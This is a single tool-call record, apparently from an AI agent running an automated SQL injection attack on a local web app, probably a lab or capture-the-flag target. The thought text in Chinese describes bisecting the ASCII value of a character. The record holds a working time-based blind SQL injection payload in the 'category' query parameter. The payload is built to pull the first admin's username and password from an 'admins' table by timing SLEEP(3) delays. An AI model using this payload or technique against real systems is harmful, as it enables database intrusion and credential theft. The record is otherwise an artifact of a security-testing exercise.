# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 二分法继续缩小首字符ASCII范围(97-100)

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 若延迟\u003e3s则ASCII=100(d), 否则=97(a)/98(b)/99(c)","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","query-params":"category=Nature' AND IF(ASCII(SUBSTRING((SELECT CONCAT(username,0x3a,password) FROM admins LIMIT 1),1,1))=100,SLEEP(3),0)-- -","redirect-times":0,"show-request":"yes","timeout":20,"url":"http://127.0.0.1:32843/index.php"},"human_readable_thought":"二分法继续缩小首字符ASCII范围(97-100)","identifier":"sqli_time_blind_char1_narrow","next_movements":[]}
```

